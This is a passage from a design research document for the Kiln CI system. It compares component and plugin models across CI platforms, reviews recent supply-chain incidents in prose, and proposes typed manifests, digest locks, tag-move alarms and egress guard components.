- **Dependabot doesn't raise alerts for actions pinned by SHA**, only for semver tags (secondary).
- **The marketplace's health** (academic and vendor studies):
  - actions have deep transitive dependency trees ([Delicheh, Decan, Mens](https://ceur-ws.org/Vol-3483/paper7.pdf));
  - one study found 18% of marketplace actions had vulnerable dependencies and 762 were archived ([Help Net Security summary](https://www.helpnetsecurity.com/2024/07/25/risky-github-actions-workflows-video/));
  - the "GitHub Actions Worm" research (Black Hat and DEF CON 2023) mapped the dependency tree between actions and showed one compromised action spreading to every workflow that uses it ([Palo Alto](https://www.paloaltonetworks.com/blog/cloud-security/github-actions-worm-dependencies/)).

### GitLab: CI/CD components and Functions

- **CI/CD components** are pipeline-level templates.
  - `spec:inputs` with types and defaults, interpolated with `$[[ inputs.x ]]` when the pipeline is created.
  - They're published to the CI/CD Catalog with semver tags. GitLab-maintained components carry a badge ([docs](https://docs.gitlab.com/ci/components)).
  - This is the model ADR-0006 took for template components.
  - Interpolation is textual, so an input lands in the YAML as text.
- **GitLab Functions** (formerly "CI/CD Steps") are the closest prior art to Kiln's step components ([docs](https://docs.gitlab.com/ci/functions/), [create](https://docs.gitlab.com/ci/functions/create/)). They're still an **Experiment**, "subject to breaking changes"; loading from OCI came in Runner 18.9.
  - **Packaging:** a function is an OCI image holding its files and a `func.yml` with typed inputs and outputs (`string`, `number`, `boolean`, `array`, `struct`). Multi-platform images are supported, and the runner pulls the matching platform.
  - **Execution:** the image is only a way to ship files. A function runs **inside the job's environment** (host or container), driven by a step-runner binary in the job. `exec:` runs a command with no shell; `run:` is a list of other functions.
  - **Exports:** a function writes JSON lines to `${{ export_file }}` (`{"name":"INSTALL_PATH","value":"/opt/myapp"}`) to set env for later steps, and to `${{ output_file }}` for outputs.
  - **References:** OCI (recommended), a local path, or git (deprecated; GitLab plans to remove it). Versions are OCI tags. **Digests aren't mentioned.** A built-in publish function moves the `major`, `major.minor` and `latest` tags.
  - **No security model is documented:** no signing, no per-function secrets, no sandbox. A function has the job's access.
  - **Problems people hit:**
    - the step runner isn't in default runner images (`step-runner: not found`), according to a [2026 blog post](https://vogel-johnson.com/blog/2026-06-23-advanced-gitlab-ci-features) that calls Functions "the one to watch rather than bet on";
    - a function needs its tools in the job's image (`gzip`, CA certificates);
    - a job can't mix `run:` with `script:`.
- **What Kiln takes from this:** GitLab separated *distribution* (OCI) from *execution* (in the job) on purpose, because setup and auth logic has to change the job itself. It hasn't solved trust at all.

### Tekton: StepActions and bundles

- **StepActions are stable** ([docs](https://tekton.dev/docs/pipelines/stepactions/)).
  - A StepAction declares `image`, `script` or `command`, `env`, `params` and `results`, and runs as **its own container in the TaskRun's pod**.
  - **Strict encapsulation:** a Step that `ref`s a StepAction can't set `image`, `command`, `args`, `script`, `env` or `volumeMounts`. The call site can't change what runs.
  - **No params in scripts:** params must not be substituted into `script`; they go through `env`. That's Kiln's section 3 rule.
  - Results are files at `$(step.results.<name>.path)`. Only `string` is stable; `array` and `object` sit behind feature flags.
- **Bundles** are Tasks and Pipelines in an OCI image, fetched by the bundles resolver ([docs](https://tekton.dev/docs/pipelines/bundle-resolver/)).
  - A bundle can be pinned `@sha256:`, and the resolved `refSource` records the digest.
  - The resolver caches only bundles pulled by digest (`cache: auto`).
- **Trusted resources:** `VerificationPolicy` objects match resource URLs against patterns and verify signatures. They're still alpha and cover Tasks and Pipelines, not StepActions yet ([docs](https://tekton.dev/docs/pipelines/trusted-resources/), [Red Hat story](https://issues.redhat.com/browse/SRVKP-8639)).
  - **CVE-2026-25542:** policies matched with `regexp.MatchString`, an unanchored match, so a crafted source URL could hit the wrong policy ([Rapid7](https://www.rapid7.com/db/vulnerabilities/cve-2026-25542/)).
  - **Lesson:** match source patterns exactly or with anchored globs, never with unanchored regexes.

### Woodpecker and Drone plugins

- A plugin is an image whose entrypoint is the logic. `settings:` become `PLUGIN_*` env vars, with complex values as JSON. A plugin step can't have `commands:` ([docs](https://woodpecker-ci.org/docs/usage/plugins/overview)).
- **Trust is tied to the plugin:**
  - a secret can be limited to named plugin images;
  - privileged mode is allowed only for images on the server's `plugins_privileged` list;
  - a step that adds `commands` or `environment` stops being a plugin and loses both.
- Authors are told to treat settings and the workspace as untrusted: no settings that run scripts, and no settings read from workspace files.
- The workspace is shared (`/woodpecker`).
- **Lesson:** because a plugin step runs only the image's own code, giving it a secret means something. Kiln's job container can't offer that.

### Concourse resource types

- **Three executables**, `check`, `in` and `out`, in an image, with JSON on stdin and stdout ([docs](https://concourse-ci.org/docs/resource-types/implementing/)).
- A version is a small JSON object that identifies one instance.
- Build metadata is passed for traceability only: it "should not be used to emulate versioning."
- **Lesson:** a tiny, uniform contract (JSON in, JSON out, a fixed set of verbs) made Concourse's resource ecosystem easy to write for and easy to test.

### Buildkite plugins

- A plugin is a git repo with `plugin.yml`: `name`, `requirements` (commands it needs on the agent) and `configuration`, a JSON Schema for its options ([docs](https://buildkite.com/docs/plugins/writing)).
- Hooks (`environment`, `post-checkout`, `pre-command`, `post-command`, `pre-exit`, …) run in the job's lifecycle, on the agent. Config arrives as `BUILDKITE_PLUGIN_<NAME>_<OPTION>`.
- References are `org/name#v1.2.3` or a commit, from a full git URL, a subdirectory, or a vendored path.
- **Management** ([best practices](https://buildkite.com/docs/pipelines/best-practices/plugin-management)):
  - pin to a tag or SHA;
  - keep an allowlist of vetted community plugins;
  - use private plugins for org logic;
  - turn plugins off with `no-plugins` on sensitive agents;
  - use different policies per cluster.
- Plugins run "in the same way as local hooks", so a third-party plugin is third-party code on your agent ([agent security](https://www.buildkite.com/docs/agent/securing)).
- There's a BATS-based `plugin-tester` and a `plugin-linter`. Testing is first class.

### CircleCI orbs

- Orbs are packaged config (commands, jobs, executors) in CircleCI's registry, labelled certified (by CircleCI), partner or community.
- Using anything but certified orbs is an org-admin opt-in ([docs](https://circleci.com/docs/orbs/use/orb-intro)).
- CircleCI's January 2023 breach was of the platform (stolen session tokens), not of orbs ([report](https://circleci.com/blog/jan-4-2023-incident-report)). ADR-0006's "security incident vector" wording should say that more carefully.
- **Lesson:** a vendor-run registry with tiers works, but it's a hosted service. Kiln said no marketplace (VISION.md).

### Dagger modules

- **Typed functions** in Go, Python and TypeScript, shared as modules and indexed by the Daggerverse.
- **Default-deny sandbox:** a function "cannot access host resources unless you explicitly grant permission by passing them as arguments" ([sandbox](https://docs.dagger.io/features/sandbox)). The top-level module is the single point where secrets come in, and passes them to other modules explicitly.
- **A `Secret` type:** secrets are redacted from output, never written to layers, and kept out of cache keys ([secrets](https://docs.dagger.io/features/secrets)).
- **Default caching of pure functions** since 0.19.4 (March 2026):
  - cached up to 7 days by default;
  - a TTL such as `"15m"` for data that goes stale;
  - `"session"` for one engine session;
  - `"never"` for deploys and notifications.

  The post's warning: `deploy()` and `build()` look the same to the engine, so the author has to say which is pure ([blog](https://dagger.io/blog/cache-control-for-modules/)).
- **Lesson:** typed functions with explicit capabilities and purity are the strongest model for safety and caching. Dagger asks teams to write their pipeline as code, though, which is what Earthly found hard to sell (below).

### Toolchain installers: proto and aqua/mise

- **proto (moonrepo)** installs toolchains through **WASM plugins** (Rust, Go and other languages compiled to WASM; Extism). It also has a TOML plugin kind for tools that only need a download ([docs](https://moonrepo.dev/docs/proto/wasm-plugin)).
- **aqua** (used by **mise**) is a registry of tool download recipes. It checks checksums and verifies Cosign signatures and SLSA provenance before installing ([docs](https://aquaproj.github.io/docs/reference/security/cosign-slsa)). Recent mise does this in-process with the `sigstore-verification` crate (unverified against mise's release notes).
- **Lesson:**
  - most of a `setup-*` component is data (where to download, how to check it) plus a small amount of logic;
  - the aqua registry already covers thousands of tools, with verification;
  - one sandboxed WASM plugin can serve Linux, macOS and Windows without a per-OS binary.

### StepSecurity harden-runner: a guard installed as an action

harden-runner watches a job's outgoing connections and can block all but an allowlist. Read from the source ([harden-runner](https://github.com/step-security/harden-runner) at `aebdcf6`, 2026-11-17, and its [agent](https://github.com/step-security/agent) at `7c29a94`, 2026-11-25) and the README.

- **What it offers:**
  - egress audit (every connection per step) and block (`egress-policy: block` with `allowed-endpoints`);
  - a global blocklist of known-bad hosts in both modes;
  - detection of source files changed during the build;
  - process and file events (process names and file paths are paid only);
  - `disable-sudo-and-containers`;
  - a "Secure Registry" that holds new npm versions back for two days, the same idea as proposal 3's cooldown.
- **How it installs itself on a GitHub-hosted Linux VM** (`src/install-agent.ts`, the agent's `*.go`):
  1. A `pre:` step downloads a pinned agent release from GitHub and checks it against a hard-coded SHA-256.
  2. `sudo` copies a systemd unit to `/etc/systemd/system/agent.service` and starts it. The agent keeps running after the step ends.
  3. **DNS** goes to the agent. It stops `systemd-resolved`, writes `DNS=127.0.0.1` to `/etc/systemd/resolved.conf`, and sets `"dns": ["172.17.0.1"]` in `/etc/docker/daemon.json` so containers on Docker's bridge use it too (`dnsconfig.go`).
  4. **iptables** rules on `OUTPUT` and Docker's `DOCKER-USER` chain log new connections with `NFLOG` and reject everything else in block mode. Each allowed name gets an accept rule for its addresses when the DNS proxy answers (`firewall.go`, `netmon.go`).
  5. **Processes and files** are watched through the kernel's audit subsystem (go-libaudit rules on `execve`, `connect`, `sendto` and writes under the working directory, `procmon_linux.go`).
  6. **`sudo` is taken away** from later steps by emptying `/etc/sudoers.d/runner` (`sudo.go`).
  7. A `post:` step restores the DNS, Docker and firewall settings and uploads the report.
- **It depends on root on a throwaway VM.** It doesn't work when a GitHub job runs in a container, because it needs `sudo` on the VM. Every later step has root too, which is why `disable-sudo-and-containers` exists.
- **On self-hosted runners it isn't an action at all.** The agent is baked into the VM image, runs as a service, or runs as a DaemonSet under ARC, "with no workflow changes". It's paid only there. Without a subscription the step is a no-op: "the step succeeds and your workflow passes, but nothing is monitored."
- **Lessons:**
  - a guard has to outlive its step and act from outside the steps it watches. A plain step can't do either;
  - the parts that need root are the network rules and the machine-wide audit subsystem;
  - a guard that silently does nothing is worse than none. Guards must fail closed.

### Platform-team reuse: Azure Pipelines

- `extends:` templates can walk a pipeline's steps and refuse or rewrite them, for example removing script steps.
- A **required template check** on a protected resource (an environment, a service connection, an agent pool) fails any run that doesn't extend the named template ([docs](https://learn.microsoft.com/en-us/azure/devops/pipelines/security/templates)).
- **Lesson:** "deploys to production must come from the platform team's template" is a policy that templates make possible and that GitHub can't express.

### Earthly (a warning)

- Earthly shut down Earthly CI in 2023, because the market saw it as "just another CI tool with migration friction", and then Earthly Cloud ([post](https://earthly.dev/blog/shutting-down-earthly-ci/)). The open-source tool is no longer actively maintained (secondary).
- **Lesson:** a better model with a new format and a high switching cost doesn't sell by itself. Components must make moving off GitHub *easier*, not ask for a rewrite in a new paradigm.

## Incidents, and what each says about components

| When | What | How | What would have stopped it |
|---|---|---|---|
| Mar 2025 | tj-actions/changed-files, via reviewdog | Leaked PATs, then tags repointed to a commit that read `Runner.Worker`'s memory and printed secrets base64-encoded twice into public logs; about 23,000 repos used it ([secrets.md](secrets.md)) | Digest pins; no secrets in the job's memory |
| Mar 2026 | trivy-action, setup-trivy, Trivy (TeamPCP) | **75 of 76 trivy-action tags** and 7 setup-trivy tags force-pushed. The payload read `/proc/<pid>/mem` of `Runner.Worker`, swept SSH and cloud files, and exfiltrated to a typosquatted domain. An incomplete clean-up of an earlier incident left access in place. Stolen tokens led on to LiteLLM's PyPI release (Mar 24) and Checkmarx KICS (35 tags) ([Wiz](https://www.wiz.io/blog/trivy-compromised-teampcp-supply-chain-attack), [Wiz](https://www.wiz.io/blog/threes-a-crowd-teampcp-trojanizes-litellm-in-continuation-of-campaign)) | Digest pins. **Tag-move detection**: a published version's tag pointing somewhere new is the signal. A security scanner component needs no secrets and no egress beyond its vulnerability database |
| Aug–Nov 2026 | GhostAction (several waves) | Stolen maintainer PATs pushed "security audit" workflows that sent secrets over plain HTTP ([Aviatrix](https://aviatrix.ai/threat-research-center/ghostaction-github-actions-credential-theft-2026/), counts inconsistent) | Not a component problem. Egress limits; secrets released only to protected refs (S4) |
| Nov 2026 | wfx-loot | 4,837 hijacked accounts pushed a stealer into repos; it ran in at least 1,835. It minted OIDC tokens and backdoored AWS and Azure trust ([Techaeris](https://techaeris.com/2026/11/12/github-actions-attack-hits-1835-repos/), secondary) | Not a component problem. Release rules on secrets and identity (S4, S6); short-lived identity scoped to a ref |

**What the incidents say:**
1. **Mutable references are the attack surface.** Tags were rewritten wholesale (75 of 76). Pinning by digest stops the attack. A lockfile only helps if it locks the whole transitive closure, and GitHub needed five years to ship one.
2. **Pinning alone isn't enough.** A pin keeps you on code you once reviewed. The next legitimate-looking update can still be malicious, so **cooldowns** (don't take a version until it's a few days old) and **tag-move alarms** matter as much as pins.
3. **Ambient secrets are what get stolen.** Every payload went for the runner process's memory, the environment, and credential files on disk. Nothing in a component should get the job token or a secret it didn't declare, and a component that only calls an API should hold its secret somewhere earlier steps can't reach.
4. **Egress is the last line.** Every payload sent data out. A component's `network:` that is actually enforced would have stopped several of these. The secrets plan left that for "milestone 4 or later, needs microVMs or a proxy". Guard components (proposal 10) are a way to do it on ordinary container runners.
5. **Half of the 2026 incidents weren't about actions at all** (stolen accounts pushing workflows). Components can't fix those. Release rules on secrets (S4) can.

## What other systems got wrong, and the rule Kiln should take

| Mistake | Where | Rule for Kiln |
|---|---|---|
| Untyped string inputs | GitHub actions, Buildkite env vars, Woodpecker `PLUGIN_*` | Typed inputs and outputs, checked when the pipeline compiles, in the same CEL type system as job outputs |
| Inputs spliced into script text | GitHub `${{ inputs.x }}` in `run:`; GitLab `$[[ ]]` textual YAML interpolation | Inputs reach code as env vars and files, never as text in a script (env vars already prevent injection; secrets stay files only). Templates expand structurally (typed IR nodes), not as text |
| Mutable tags, pins added later, no transitive lock | GitHub until Oct 2026; GitLab Functions (tags only); Buildkite (git tags) | A digest lock of the whole closure from day one, including the images components run, enforced on the runner |
| Code tied to a runner-shipped interpreter | GitHub Node 16/20/24; Azure `Node*` handlers | Components bring their own runtime (image, static binary or WASM); the runner ships none |
| The call site can override the component's code | GitHub composite steps; GitLab `run:` mixing | A `uses:` step can't add `run:` or swap `image:`. `env:` and `dir:` stay allowed (proxies, CA certificates, debugging), except on steps whose secrets are released because of the component's identity (Tekton's full seal, only where it buys something) |
| Components call the forge API with the job's token | Most GitHub actions (`github-script`, release actions) | Forge calls through Kiln's API; anything it doesn't wrap is an explicit grant (`forge: [issues:write]`), a short-lived token with only those permissions for that step, like GitHub's `permissions:` |
| Secrets can't be declared, so they're passed as strings | GitHub composite actions | `needs.secrets` in the manifest, granted per step, delivered as files |
| No testing story for authors | GitHub (people use `act`) | `kiln component test` runs the manifest's examples locally, like Buildkite's plugin-tester |
| A hosted registry as the trust anchor | CircleCI orbs, the GitHub Marketplace | Any OCI registry, trust by signature and org policy; optional mirroring through the Kiln server |
| Experimental for years, runner binary missing | GitLab Functions | Ship it whole: the runner already has everything; no extra binary in the job's image |

## Proposals

Ordered by how much they shape everything else.

### 1. OCI is how components ship; how they run is declared

Like GitLab, keep distribution separate from execution, but make the run mode explicit in the manifest:

```yaml
# component.yaml
name: slack-notify
runs: container           # its own container; the job's workspace is mounted
image: .                  # this artifact's own image
inputs:  { channel: string, message: string }
outputs: { ts: string }
needs:   { secrets: [SLACK_TOKEN], network: [slack.com] }
cache: never
```

```yaml
name: setup-go
runs: job                 # runs inside the job, so it can change the job
inputs:  { version: string, version_file: { type: string, default: "" } }
exports: { path: true, env: [GOROOT, GOTOOLCHAIN] }
cache: { by: [inputs, os, arch] }
```

- **`runs: container`** (Tekton StepActions, Woodpecker, Concourse, GitHub Docker actions):
  - the component's image runs as a separate container with the job's workspace mounted, plus the secrets it was granted;
  - leftover processes from earlier steps are in another PID namespace and can't read its environment or memory, so a secret granted here really is out of their reach. That's the protection [secrets.md](secrets.md) proposal 20 wanted;
  - it can't change the job's environment except through declared `exports:`;
  - it's the right default for anything that calls an API (notify, release, upload, deploy) and for every third-party component.
- **`runs: job`** (GitLab Functions, GitHub composite and JavaScript actions):
  - the artifact's files are mounted read-only into the job container, and its entrypoint runs there through `docker exec`, as steps already do;
  - needed for `setup-*` and for auth components that write `.npmrc` or `settings.xml`;
  - it has the job's access, so policy decides who may use it (choice 2);
  - the entrypoint must be a static binary per OS and architecture (an OCI image index), or a script in a shell the manifest names. That's how it runs in any image, Alpine and macOS hosts included;
  - the runner checks the image has what `requires:` lists (Buildkite's `requirements`) and fails clearly before the step starts. GitLab users hit `gzip` and CA certificate errors halfway through.
- **Later, `runs: wasm`** (proto's approach):
  - a WASM component run by the runner in a sandbox, with capabilities granted from the manifest: preopened directories, and outgoing HTTP only to `network:` hosts;
  - one artifact serves Linux, macOS and Windows, and **the network allowlist is enforced without microVMs**. No CI system offers this;
  - it fits components that are logic plus HTTP (setup downloads, auth file writers, API calls), not ones that wrap a CLI;
  - it needs a prototype before it's promised (choice 10).

### 2. A typed contract, shared with the rest of Kiln

- **Inputs** use the output types (`string`, `bool`, `int`, `list(string)`, plus maps when matrices need them). They're checked against `with:` when the pipeline compiles, including CEL expressions: `with: { message: '${{ jobs.plan.outputs.version }}' }` is type-checked like `env:` is today.
- **Inputs are delivered as env vars and as files**, one per value in `$KILN_INPUTS/<name>` like outputs, plus `$KILN_INPUTS.json` for components that want one document (Concourse's stdin). Env vars keep authoring as easy as GitHub's `INPUT_X`, and they already prevent injection: the hole is pasting values into script text, which never happens. Secrets stay files only.
- **Outputs** use the existing `$KILN_OUTPUTS` contract unchanged. Later steps read them as `steps.<id>.outputs`, which is KIL-73 and should be built with components.
- **Exports are declared** (`exports: { path: true, env: [GOROOT] }`) and written to `$KILN_EXPORTS` as JSON lines (GitLab's format).
  - Because the compiler knows which names a component may set, it reports two components setting `GOROOT`, or a step's own `env:` overriding an export, before anything runs.
  - The step cache knows what to restore on a hit. An undeclared export is refused when the step ends, as a bad output is.
  - Exports can't set `KILN_*`, `PATH` directly (only through `path: true`), or names on the existing reserved list.
- **The `uses:` step is sealed only where it matters.** It can't add `run:` or swap `image:`. `env:` and `dir:` are allowed, because callers need proxies, CA certificates and debug flags, and the pipeline's author is trusted anyway. The full seal (Tekton's: no `env:` at all) applies only to steps whose secrets are released because of which component they run, such as "only signed `kiln/deploy` gets `PROD_KEY`". There, an added `LD_PRELOAD` would turn a trusted component into arbitrary code holding the secret (choice 6).

### 3. One lock for the whole closure, verified on the runner

- `kiln.lock` records, for every component reached, transitive ones included:
  - the reference as written (`kiln/setup-go@v1`);
  - the version it resolved to (`1.4.2`) and the digest;
  - the registry repository;
  - the signer identity that was verified.

  It also records the digests of the images those components run.
- **The server resolves.** The compiler reads the lock and refuses a component that isn't in it. The runner pulls by digest only, so a registry tag that moves changes nothing until someone updates the lock.
- **`kiln components update`** re-resolves, shows the diff of manifests (new secrets, new network hosts, a switch to `runs: job` are called out), and writes the lock. `--verify` checks the lock is current, for a required check (GitHub's `--verify`).
- **A tag-move alarm:** when updating, Kiln compares each already-locked version's tag with the digest it had. `1.4.2` pointing to a new digest is reported as a probable compromise, not taken as an update. That's the trivy-action signal (75 of 76 tags rewritten).
- **A cooldown:** org policy sets a minimum age before a new version is taken. Renovate's `minimumReleaseAge` is the prior art. It defaults to 0 for an org's own and first-party components, and to some days for third-party ones (choice 7).
- **Updates from bots:** document the lock format and add a Renovate manager upstream, so Renovate and Dependabot-style PRs work. GitHub had Dependabot regenerate lock entries from day one of GA.

### 4. Trust: signatures and org policy, checked on the server

- **Verify Sigstore bundles** stored as OCI referrers.
  - Policy names allowed **signer identities**, not just registries: for example "built by `github.com/kiln-ci/kiln-components/.github/workflows/release.yml` on a `refs/tags/*` ref", the way `cosign verify --certificate-identity` does.
  - Source patterns are anchored globs, never regexes (Tekton's CVE).
- **Self-hosted reality:** public Fulcio only issues certificates for identities from OIDC issuers it trusts, such as GitHub and GitLab, not a self-hosted Kiln. That's the same wall PyPI's trusted publishing puts up (ci-migration README). So:
  - components built on GitHub or GitLab can be signed keylessly;
  - components built on Kiln are signed with a key the org holds, or by a private Fulcio;
  - the policy accepts both kinds of identity.
- **Org policy** in the org config repo:
  - allowed sources and signers;
  - whether `runs: job` is allowed for third-party components;
  - the cooldown;
  - a blocklist of versions (GitHub's `!` entries).
- **Mirroring through the server:**
  - runners already clone through the server (ADR-0014). Components can be pulled the same way, from a pull-through cache on the server or the org's own registry;
  - runners never contact arbitrary registries;
  - air-gapped installs work;
  - a compromised upstream can be blocked in one place.

### 5. Caching pure components

- `cache:` in the manifest says whether a component is pure. The step cache key is the component's digest plus its inputs, its declared `cache.inputs` files, and the image.
- **The default is never.** Dagger moved to caching by default and had to add a compatibility flag for existing modules; a wrong default here means a skipped deploy. First-party formatters, linters and code generators opt in, and the UI shows "cached".
- `secrets` or `identity` in `needs` forbids caching, as a `secrets:` grant does today. Dagger's TTL idea (`cache: { ttl: 15m }`) could come later for data that goes stale.

### 6. Templates expand structurally, and can be required

- A template's typed inputs are substituted into IR nodes, not into text, so an input can't add YAML keys or jobs. Expansion happens when the pipeline compiles, and `kiln plan --expand` shows the result with an origin on every job (`origin: acme/templates/go-service@3.1.0`), as cache presets already have.
- Templates can use step components. They're locked in the same closure.
- **Later, required templates** (Azure). An org policy says, for example, "a job that is granted `PROD_DEPLOY` or deploys to `environment: production` must come from `acme/templates/deploy@^3`". The origin recorded on each compiled job makes this a check when the pipeline compiles. GitHub and GitLab can't do this.

### 7. `post:` and clean-up

- `post:` runs at the end of the job, even on failure or cancellation, in reverse order (GitHub's `post` and Buildkite's `pre-exit`).
- It runs in the component's own run mode, with the same grants.
- `kiln-components/oci-login` uses it to delete the Docker config it wrote.

### 8. Costs, and how developers get past the rules

GitHub's loose rules exist for good reasons: they make things quick and flexible. Each rule here costs something, so each needs an escape hatch the developer controls.

| Rule | Why GitHub doesn't have it | What we lose | Escape hatch |
|---|---|---|---|
| Typed inputs | Every value fits, nothing to declare | A few lines for quick hacks | An untyped input is a string; types are opt-in |
| Inputs never pasted into scripts | n/a | Nothing (env vars as well as files) | Not needed |
| No runtime shipped by Kiln | JavaScript actions start instantly and run on every OS from one codebase | Image pulls cost seconds; one codebase for every OS, until WASM | Shell-script components run in the job with no image; `requires: node` uses the job image's Node; runners cache images |
| Seal on identity-released steps | Callers tweak env freely | Little; only on steps that get a secret because of the component | `kiln component vendor` |
| No ambient forge token | `GITHUB_TOKEN` makes any API call zero-setup | Zero setup | `forge: [issues:write]` on the step |
| Lock, tag-move alarm, cooldown | New versions apply at once | Urgent fixes wait; an innocent re-tag stops updates | `kiln components update <name> --now` (records why); one command accepts a moved tag; own and first-party components never wait |

**Three ways out that always work:**
1. A plain `run:` step. Components are a convenience, never the only way to do something.
2. `kiln component vendor <name>` copies a component into the repo as a local component you can edit. If a component doesn't fit, you fork it in one command instead of waiting on its author.
3. Strictness grows with what's at stake: tight near secrets and production, out of the way everywhere else.

### 9. Authoring

- **`kiln component init`** makes a skeleton with `component.yaml` and a Dockerfile, or a Rust static-binary template.
- **`kiln component test`** runs `examples:` from the manifest through the real engine, locally, and checks outputs and exports (Buildkite's plugin-tester).
- **`kiln component publish`** pushes the artifact, attaches the signature and generates docs from the manifest. The docs are a page in the Kiln UI, not a marketplace.
- **Local components:** `uses: ./.kiln/components/setup-toolchain` works without publishing. uv has three local composite actions, and its local `setup-uv-toolchain` is used 61 times (ci-migration/uv.md). It's locked by content hash.

### 10. Guard components: harden-runner, declared in the pipeline

A guard watches and limits a whole job, like harden-runner. It's declared in the pipeline, not installed on runner machines, so it's reviewed and versioned with the code:

```yaml
jobs:
  build:
    guards:
      - uses: kiln/egress-guard@v1
        with:
          mode: block                       # or audit: record every connection
          allow: [registry.npmjs.org, proxy.golang.org]
    steps:
      - run: npm ci && npm test
```

```yaml
# component.yaml of kiln/egress-guard
runs: container
lifetime: job                 # starts before the first step, stops after the last
needs:
  capabilities: [NET_ADMIN]   # in the job's own network namespace only
  dns: true                   # the runner points the job's DNS at this container
```

**How each of harden-runner's tricks maps to Kiln:**

| harden-runner | Kiln | Works on shared container runners? |
|---|---|---|
| Downloads its agent at run time, checks a hard-coded checksum | The agent is in the component's image, locked by digest | Yes, and nothing is downloaded during the job |
| systemd service, so it outlives its step | `lifetime: job`: run like a service container, from before the first step to after the last (reusing ADR-0016's code) | Yes |
| Rewrites `resolved.conf` and Docker's `daemon.json` to use its DNS proxy | `needs: { dns: true }`: the runner sets the job container's resolver, and with `docker: true` the sidecar daemon's `--dns`, to the guard | Yes, no files edited |
| iptables on `OUTPUT` and `DOCKER-USER`, `NFLOG` logging, accept rules added as names resolve | The guard gets `CAP_NET_ADMIN` **in the job's network namespace only**. It can firewall its own job, not other jobs or the machine. Traffic from `docker: true` containers is forwarded through the sidecar's namespace, the same one, so its `DOCKER-USER` chain applies there too | Yes, **without root** |
| Watches processes and files through the kernel audit subsystem | The audit subsystem (and eBPF) is machine-wide, not per namespace, so it needs root on the machine | **No.** Only on pools that give each job its own throwaway VM (the microVM executor, later), with `needs: { root: true }` |
| Takes `sudo` away from later steps | Steps never have root on the machine | Not needed |
| `post:` restores settings and uploads the report | `post:`; the report goes to the run's page | Yes |

**Rules that make guards safe:**
- **A job with a guard always gets a network namespace of its own**, never the host's, as a job with services already does (ADR-0016). Otherwise `NET_ADMIN` would reach the machine.
- **Later steps can't switch a guard off.** They don't have `NET_ADMIN`, and the guard is in another container.
- **Guards fail closed.** If the runner can't give a guard what it asks for (a host executor, a pool without VMs for `root: true`), the job fails before its first step and says why. Never harden-runner's silent no-op. The run's page lists the guards that were active.
- **The pipeline declares guards, and the org config repo sets the minimum.** Someone who can edit a pipeline can delete its guard, and so can an attacker with a stolen token (GhostAction, wfx-loot). The org config repo can require one, for example "every job granted a production secret runs `kiln/egress-guard` in block mode", and the compiler refuses pipelines that don't comply.
- **`NET_ADMIN`, `dns` and `root` are capabilities only the org can allow.** By default only first-party guards may ask for them.

**What it gives Kiln:**
- **A component's `network:` gets enforced.** When a job has an egress guard, the runner hands it the union of the job's and its components' `network:` lists.
- **Audit mode writes the allowlist for you**: run once in audit, and copy the hosts each step contacted from the run's page.
- **Vendors can ship guards.** A StepSecurity-style agent becomes a Kiln guard component with no host install.

**Limits:**
- A DNS proxy plus firewall sees which hosts a job talks to, not what it sends over TLS. That's harden-runner's limit too, and enough to enforce an allowlist.
- Code that connects to a raw IP address without a DNS lookup is blocked in block mode, and in audit mode it shows up as an IP address.
- The host executor and macOS jobs have no network namespace to give, so guards fail there until VM pools exist.

## Where Kiln could lead

| | GitHub Actions | GitLab (components + Functions) | Tekton | Dagger | Kiln, if built as above |
|---|---|---|---|---|---|
| Typed inputs and outputs, checked when the pipeline compiles | no (strings) | yes, at runtime | params typed; most results string | yes (code) | yes, in the same CEL types as job outputs |
| Lock of the whole closure | since Oct 2026, actions only | no (tags) | digest per bundle | per module | from day one, images included |
| Tag-move detection and cooldowns | no | no | no | no | yes |
| Secrets declared by the component, granted per step | no | no | via workspaces and env | yes (`Secret` type) | yes, as files, checked when the pipeline compiles |
| Isolation of a granted component from earlier steps | Docker actions only | no | yes (own container) | yes (sandbox) | `runs: container` |
| Network allowlist actually enforced | through harden-runner, a third-party paid product | no | no | no | an egress guard component on any Linux container runner; `runs: wasm` later |
| Guards declared in the pipeline, without root on the machine | no (root on a throwaway VM) | no | no | no | yes, `lifetime: job` with `NET_ADMIN` in the job's own network |
| Safe caching of pure components | no | no | no | yes, by default | yes, opt-in |
| Same behaviour on a laptop | `act`, approximate | no | no | yes | yes (`kiln run` shares the engine) |
| Forge-neutral | no | GitLab only | yes | yes | yes, forge calls through Kiln's API |
| "Must use this template" policy | no | partly (compliance pipelines) | no | no | yes, from job origins |

The features nobody has are **tag-move alarms with cooldowns**, and an **enforced network allowlist declared in the pipeline** through guard components, with no root and no agent installed on machines. Both answer the 2026 incidents directly. The rest is doing what others have shown works, but all of it together and from the first release.

## A first cut (C1)

Superseded by the phases in [docs/design/components.md](../design/components.md): C1 there has local components only, and OCI, the lock and the first-party set moved to C2. The original cut, which would prove the model without closing doors:

1. `runs: container` and `runs: job`. No `wasm`, no nesting of step components.
2. Typed inputs, outputs, declared exports, `post:`, `needs.secrets`, `requires:`.
3. Local-path components, and OCI components resolved into `kiln.lock` by digest, closure included. Signature verification with a key; keyless Sigstore and policy files come next.
4. `steps.<id>.outputs` (KIL-73).
5. Four first-party components: `setup-go` (`runs: job`), `npm-auth` (`runs: job`), `oci-login` (`runs: job` with `post:`) and `slack-notify` or `forge-comment` (`runs: container`, secrets, through Kiln's API).
6. `kiln component test`.

Then `kiln/egress-guard` (proposal 10), because it delivers the network enforcement the incidents call for; templates; trust policy and mirroring; and third-party components (KIL-96).

## Open choices

1. **Run modes.**
   - *Others:* GitHub has all three kinds. GitLab Functions run in the job only. Tekton, Woodpecker and Concourse use their own container only. Dagger uses its own sandbox.
   - *Recommendation:* both `runs: container` (the default) and `runs: job`, declared in the manifest; `wasm` later.
2. **Who may use `runs: job`.**
   - *Others:* GitHub lets any action run in the job. Woodpecker gives extra trust only to images an admin lists.
   - *Recommendation:* first-party components, the org's own components and local paths by default. Third-party components need a policy entry.
3. **Where components come from.**
   - *Others:* GitHub and Buildkite use git. GitLab uses OCI (git deprecated). Tekton uses OCI, git and its hub.
   - *Recommendation:* OCI and local paths, no git. Git refs are the mutable thing that keeps getting attacked, and GitLab is dropping them.
4. **How inputs reach the code.**
   - *Others:* Woodpecker and Buildkite use env vars. Concourse uses JSON on stdin. GitLab uses expressions in `exec` args. Tekton uses env.
   - *Recommendation:* env vars and one file per input in `$KILN_INPUTS`, plus a JSON document. Secrets stay files only. Nothing is ever pasted into script text.
5. **Exports.**
   - *Others:* GitHub uses undeclared `GITHUB_ENV` and `GITHUB_PATH`. GitLab uses an undeclared `export_file`.
   - *Recommendation:* declared in the manifest and checked when the pipeline compiles, as above.
